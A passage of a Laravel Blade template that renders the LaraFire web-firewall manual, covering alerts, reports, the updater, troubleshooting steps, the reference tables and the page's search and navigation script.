                    <li>{!! larafire_t('<strong>Dashboard</strong> shows trends, top attacking IPs, rules triggered and live attacks.') !!}</li>
                    <li>{!! larafire_t('<strong>Monitor entries</strong> — checks in <em>Monitor only</em> are logged with the level <em>monitor</em> and were not blocked. Each entry shows what the check found.') !!}</li>
                    <li>{!! larafire_t('<strong>Email alerts</strong> — Settings → Notifications sends a mail for each detected attack.') !!}</li>
                    <li>{!! larafire_t('<strong>How emails are sent</strong> — Settings → Email notifications → <em>Send emails with</em>: <em>Automatic</em> uses your app\'s mail gateway when it has one, otherwise the <code>MAIL_*</code> settings in <code>.env</code>; or choose the <code>.env</code> settings, or LaraFire\'s own SMTP server. <em>Send test email</em> tries the choice before you save it.') !!}</li>
                    <li>{!! larafire_t('<strong>Security report</strong> — view, print or download as PDF from <em>Report</em>, send it on demand, or schedule it daily/weekly in Settings.') !!}</li>
                </ul>
                <p class="fs-sm mb-0">{!! larafire_t('Scheduled reports need Laravel\'s scheduler running (<code>php artisan schedule:run</code> every minute via cron), or call <code>php artisan firewall:send-report --scheduled</code> from your own cron.') !!}</p>
            </div>
        </section>

        {{-- 10. Updates --}}
        <section id="updates" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">{{ larafire_t('Updates') }}</h2>
                <p>{!! larafire_t('LaraFire checks for new releases every :hours hours and shows a notice on the Overview. :page has :check and :update.', ['hours' => (int) config('firewall.updates.check_interval_hours', 12), 'page' => $link($settingsUrl, 'Settings → Updates', '#larafire-updates'), 'check' => '<em>'.e(larafire_t('Check for updates')).'</em>', 'update' => '<em>'.e(larafire_t('Update now')).'</em>']) !!}</p>
                <ol>
                    <li>{!! larafire_t('<strong>Compatibility check</strong> — the new release must support your PHP and Laravel versions and required PHP extensions, and must not be a new major version. Composer then does a dry run of the whole dependency tree. If anything fails, the update is refused and nothing is changed.') !!}</li>
                    <li>{!! larafire_t('<strong>Backup</strong> — settings, custom rules, <code>composer.json</code>/<code>composer.lock</code> and a published <code>config/firewall.php</code> are saved to <code>storage/app/larafire/updates</code>.') !!}</li>
                    <li>{!! larafire_t('<strong>Install</strong> — Composer installs the new version, new LaraFire migrations run and caches are refreshed, with live progress.') !!}</li>
                    <li>{!! larafire_t('<strong>Verify or restore</strong> — the app is booted with the new code. If any step fails, the previous version and settings are restored automatically.') !!}</li>
                </ol>
                <p class="fs-sm mb-0">{!! larafire_t('The web server needs write access to <code>composer.json</code>, <code>composer.lock</code> and <code>vendor/</code>. If it doesn\'t, the check stops before anything changes and names the files, the user the site runs as and the fix; the simplest is <code>php artisan larafire:update</code> over SSH. On Windows, if another program has <code>bootstrap/cache/packages.php</code> open, the updater waits and tries again. Major versions must be upgraded manually following the release notes.') !!}</p>
            </div>
        </section>

        {{-- 11. Troubleshooting --}}
        <section id="troubleshooting" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">{{ larafire_t('Troubleshooting') }}</h2>

                <h3 class="h6 fw-semibold">{{ larafire_t('Real visitors are being blocked') }}</h3>
                <ol class="fs-sm">
                    <li>{!! larafire_t('Open :page and find their requests — the :column column says which detector fired.', ['page' => $link($logsUrl, 'Attack logs'), 'column' => '<em>'.e(larafire_t('rule')).'</em>']) !!}</li>
                    <li>{{ larafire_t('Unblock their IP on the IP lists page (auto-block may have blacklisted it).') }}</li>
                    <li>{!! larafire_t('Switch to the <em>Basic</em> profile, or turn that one rule off in <em>Custom</em>.') !!}</li>
                    <li>{!! larafire_t('If one of the newer checks causes it, set that check to <em>Monitor only</em> on the Protection page while you look into it.') !!}</li>
                    <li>{!! larafire_t('If a specific form field triggers it, add the field name to that rule\'s <code>except_inputs</code>.') !!}</li>
                </ol>

                <h3 class="h6 fw-semibold">{{ larafire_t('Everyone is blocked at once') }}</h3>
                <p class="fs-sm">{!! larafire_t('Almost always a reverse proxy that isn\'t trusted: every request appears to come from the proxy IP, so one auto-block hits everybody. Configure <code>trustProxies</code> (see <a href="#quick-start">Quick start</a>), then remove the proxy IP from the blacklist.') !!}</p>

                <h3 class="h6 fw-semibold">{{ larafire_t('I locked myself out') }}</h3>
                <p class="fs-sm">{{ larafire_t('From the server, unblock and whitelist your IP:') }}</p>
                <pre class="bg-body-tertiary border rounded p-2 fs-xs">php artisan larafire:ipunblock YOUR.IP
php artisan larafire:ipallow YOUR.IP --reason="Admin"</pre>
                <p class="fs-sm">{!! larafire_t('Or switch the whole firewall off with <code>php artisan larafire:stop</code>, log in and fix the cause, then <code>php artisan larafire:start</code>. <code>FIREWALL_ENABLED=false</code> in <code>.env</code> only works while the switch has never been saved in Settings; the switch wins, and <code>larafire:status</code> shows which one is in charge.') !!}</p>

                <h3 class="h6 fw-semibold">{{ larafire_t('Mobile app or API clients are blocked') }}</h3>
                <p class="fs-sm">{!! larafire_t('Send <code>X-Client-Channel: mobile</code> (or <code>api</code>) so browser-only checks are skipped, or serve them under <code>/api</code>. Partner servers with fixed IPs can be whitelisted.') !!}</p>

                <h3 class="h6 fw-semibold">{!! larafire_t('<code>route:cache</code> fails: "Another route has already been assigned name [admin.firewall.…]"') !!}</h3>
                <p class="fs-sm">{!! larafire_t('An older full <code>Modules/Firewall</code> module (with its own routes) is still in the app. LaraFire stays inactive while it is enabled; run <code>php artisan larafire:install</code> to back it up to <code>storage/app/larafire/</code> and replace it. Your rules, IP lists and logs are kept. To go back: <code>php artisan larafire:uninstall --restore-legacy-module</code>.') !!}</p>

                <h3 class="h6 fw-semibold">{{ larafire_t('A change doesn\'t take effect') }}</h3>
                <p class="fs-sm">{!! larafire_t('Settings and rules are cached for up to 5 minutes and IP lists for 1 minute; saving in the admin clears them, and so does <code>php artisan larafire:restart</code>. If you edited <code>.env</code> or <code>config/firewall.php</code> with config caching on, run <code>php artisan config:clear</code>.') !!}</p>
                <p class="fs-sm">{!! larafire_t('Saving Settings shows each step and finishes only when LaraFire answers again with the new settings. If it ends with “Saved, check needed”, reload the page.') !!}</p>

                <h3 class="h6 fw-semibold">{{ larafire_t('Firewall is not in the starter-kit sidebar') }}</h3>
                <p class="fs-sm mb-0">{!! larafire_t('After <code>php artisan larafire:menu --install</code>, the app\'s assets must be rebuilt. The command offers to do it with your package manager, or pass <code>--build</code>. If the Rust tools in the build (Vite+, Rolldown, Tailwind CSS 4) cannot start their thread pool, LaraFire builds again with one thread by itself; there is no need to type <code>RAYON_NUM_THREADS=1</code>.') !!}</p>
            </div>
        </section>

        {{-- 12. Reference --}}
        <section id="reference" class="card mb-4 lf-manual-section">
            <div class="card-body">
                <h2 class="h5 fw-semibold mb-3">{{ larafire_t('Reference') }}</h2>

                <h3 class="h6 fw-semibold">{{ larafire_t('Environment variables') }}</h3>
                <div class="table-responsive mb-3">
                    <table class="table table-sm fs-xs align-middle">
                        <thead><tr><th>{{ larafire_t('Variable') }}</th><th>{{ larafire_t('Default') }}</th><th>{{ larafire_t('Purpose') }}</th></tr></thead>
                        <tbody>
                            @foreach ($envVars as [$var, $default, $purpose])
                                <tr><td><code>{{ $var }}</code></td><td class="text-nowrap">{{ $default }}</td><td>{{ $purpose }}</td></tr>
                            @endforeach
                        </tbody>
                    </table>
                </div>
                <p class="fs-sm">{!! larafire_t('Every option, including patterns and thresholds, is documented in <code>config/firewall.php</code>. Publish it with <code>php artisan vendor:publish --tag=larafire-config</code>.') !!}</p>

                <h3 class="h6 fw-semibold">{{ larafire_t('Artisan commands') }}</h3>
                <div class="table-responsive mb-3">
                    <table class="table table-sm fs-xs align-middle">
                        <tbody>
                            @foreach ($commands as [$cmd, $what])
                                <tr><td class="text-nowrap"><code>{{ $cmd }}</code></td><td>{{ $what }}</td></tr>
                            @endforeach
                        </tbody>
                    </table>
                </div>

                <h3 class="h6 fw-semibold">{{ larafire_t('Middleware') }}</h3>
                <p class="fs-sm">{!! larafire_t(':all runs every enabled detector and is attached to :groups automatically. Individual detectors are available as :detectors … and :whitelist for allowlist-only route groups.', ['all' => '<code>firewall.all</code>', 'groups' => '<code>'.e(implode(', ', (array) config('firewall.middleware_groups', []))).'</code>', 'detectors' => '<code>firewall.sqli</code>, <code>firewall.xss</code>, <code>firewall.ip</code>', 'whitelist' => '<code>firewall.whitelist</code>']) !!}</p>

                <h3 class="h6 fw-semibold">{{ larafire_t('Permissions') }}</h3>
                <p class="fs-sm mb-0">{!! larafire_t('With Spatie permissions installed and the Firewall permissions seeded, access is controlled per action: :permissions. Without them, any logged-in user can open the admin (auth mode :mode). The admin UI lives at :path.', ['permissions' => e(implode(', ', \Larafire\Http\Controllers\FirewallManualController::PERMISSIONS)), 'mode' => '<code>'.e(config('firewall.auth.mode', 'hybrid')).'</code>', 'path' => '<code>'.e($basePath).'</code>']) !!}</p>
            </div>
        </section>
    </div>
</div>

<style>
    .lf-manual-toc { position: sticky; top: 1rem; }
    .lf-manual-toc .nav-link.active { font-weight: 600; color: var(--bs-primary, #0d6efd); }
    .lf-manual-section { scroll-margin-top: 1rem; }
    .lf-manual mark { padding: 0 .1em; }
    .lf-manual-logo { height: 44px; width: auto; }
    .lf-manual-header h5 { font-size: 1.15rem; }
    .lf-manual-version { display: inline-block; margin-left: .4rem; padding: .1rem .5rem; border-radius: 999px; font-size: .7rem; font-weight: 600; vertical-align: middle; color: #c2410c; background: rgba(249, 115, 22, .12); }
    @media (max-width: 575.98px) { .lf-manual-logo { height: 34px; } }
</style>

<script>
document.addEventListener('DOMContentLoaded', function () {
    const sections = Array.from(document.querySelectorAll('.lf-manual-section'));
    const links = Array.from(document.querySelectorAll('[data-toc]'));
    const search = document.getElementById('lf-manual-search');
    const empty = document.getElementById('lf-manual-empty');

    // Highlight the section in view.
    if ('IntersectionObserver' in window) {
        const observer = new IntersectionObserver((entries) => {
            entries.forEach((entry) => {
                if (entry.isIntersecting) {
                    links.forEach((a) => a.classList.toggle('active', a.dataset.toc === entry.target.id));
                }
            });
        }, { rootMargin: '-20% 0px -70% 0px' });
        sections.forEach((s) => observer.observe(s));
    }

    // Filter sections (and individual rule cards) by text.
    search?.addEventListener('input', () => {
        const q = search.value.trim().toLowerCase();
        let shown = 0;
        sections.forEach((section) => {
            const match = q === '' || section.textContent.toLowerCase().includes(q);
            const headingHit = section.querySelector('h2').textContent.toLowerCase().includes(q);
            // Inside "Detection rules", show only the matching rule cards.
            section.querySelectorAll('.lf-manual-rule').forEach((card) => {
                card.classList.toggle('d-none', q !== '' && ! headingHit && ! card.textContent.toLowerCase().includes(q));
            });
            section.classList.toggle('d-none', ! match);
            links.find((a) => a.dataset.toc === section.id)?.classList.toggle('d-none', ! match);
            if (match) { shown++; }
        });
        empty.classList.toggle('d-none', shown > 0);
    });
});
</script>
@endsection
